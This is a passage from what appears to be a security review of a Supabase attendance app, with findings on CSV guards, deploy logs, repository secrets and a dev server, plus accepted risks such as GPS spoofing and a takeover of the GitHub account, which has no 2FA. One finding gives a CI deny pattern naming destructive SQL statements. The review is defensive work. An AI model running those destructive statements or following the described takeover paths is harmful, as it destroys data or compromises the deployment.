| G-12 | Low | The `toCsv` guard turns negative numbers into text (`-1` becomes `'-1`). Usability only. | Optional: skip the guard when `typeof v === 'number'` (a number cannot hold a formula). `tests/report.test.js` asserts the current rule and would change. |
| G-13 | Low | Missing structural rules (T-09). | No views or materialized views in `public` unless `security_invoker = true`. Helpers live in `private`. One signature per RPC name. |
| G-14 | Low | Control and bidi characters in names, codes and labels can spoof the UI and CSV. | Optional: `invalid_input` when text contains U+0000 to U+001F, U+007F, U+202A to U+202E or U+2066 to U+2069. |
| G-15 | Medium | Section 12 DB deploy is not atomic (T-37). | `psql --single-transaction -v ON_ERROR_STOP=1 -f supabase/schema.sql` in `db-deploy.yml` (devops). |
| G-16 | Medium | Postgres error DETAIL lines and `select` output can print employee data into the public DB-deploy log (T-43). | Add `-q -v VERBOSITY=terse` to that psql call. Contract rule: `schema.sql` contains no data-returning `select`. |
| G-17 | Medium | Section 12 says "additive only", but nothing enforces it (T-47). | A CI step fails when `schema.sql` matches `drop table`, `drop schema`, `truncate`, `alter table ... drop`, or `delete from` / `update` outside a function body. `drop policy|function|trigger if exists` stays allowed for re-runs. Make the `production` reviewer required. |
| G-18 | Low | `scripts/serve.mjs` serves the whole repo and ignores `Host` (T-48). | 403 unless `Host` is `localhost:5173` or `127.0.0.1:5173`. Optional: serve only `index.html`, `css/` and `js/`. |
| G-19 | Low | Repo settings are not in the README (T-42, T-44, T-45). | README: secret scanning and push protection on; default workflow permissions read-only; Actions cannot approve PRs; approval required for all outside collaborators. |
| G-20 | Medium | README stores `SUPABASE_DB_URL` and the Cloudflare secrets as **repository** secrets (T-41, T-46). The `production` environment's main-only rule protects only environment secrets, so a workflow pushed on any branch can read them. | Make them environment secrets: `SUPABASE_DB_URL` in `production`, the Cloudflare pair in a `cloudflare` (or the same) environment, both limited to `main`; give the ci-deploy deploy job `environment:`; delete the repository copies. |

## 8. Accepted risks

- The anon key and project URL are public by design.
- Anyone can send unlimited requests with the anon key (PostgREST, Auth, Realtime, `ping`). Free-tier quotas cap the damage.
- Failed RPC calls are not rate-limited, because their log row rolls back with the call.
- Sessions live in browser storage. Static hosting has no httpOnly cookies.
- HR is fully trusted. The project owner and dashboard members bypass every control.
- Supervisors can rewrite their team's history inside the allowed window (audited).
- A meta CSP cannot set `frame-ancestors` or `report-uri`.
- Data is kept indefinitely until HR decides on retention.
- A fake GPS position passes the zone check (T-75). A page that stops pinging is never checked out automatically (T-76).
- Since spec M a fake GPS position also pays comp-off: it can hold a labourer's evening ON "inside" a zone, and that time becomes automatic overtime (8 h = 1 comp-off day). The control is the approval: the supervisor or HR sees the ON, OFF and last-sighting times.
- **No 2FA on the code GitHub account (owner's decision, S-11).**
  - **Risk:** a password takeover of that account can push to `main`. That deploys the app (Pages, plus `schema.sql` through db-deploy) and can replace the repo's Actions secrets, or push a workflow on `main` that uses them.
  - **What limits it for the backups:** the backup files live in the owner's Google Drive, which the code account can't reach. The Apps Script is pasted in by hand, so a push doesn't change it. A push can change `backup_page` through db-deploy, like any other function, but it can't delete or read the files already in Drive (5.28). Every change to `main` shows in the history and in GitHub's push emails.
  - **Not limited:** the live app and database schema. A takeover can change both through a normal push.
  - **Mitigation the owner keeps:** a long unique password, a passkey if the owner later agrees, and review of push notification emails.
  - **Revisit** if the code account gains collaborators or other repos.
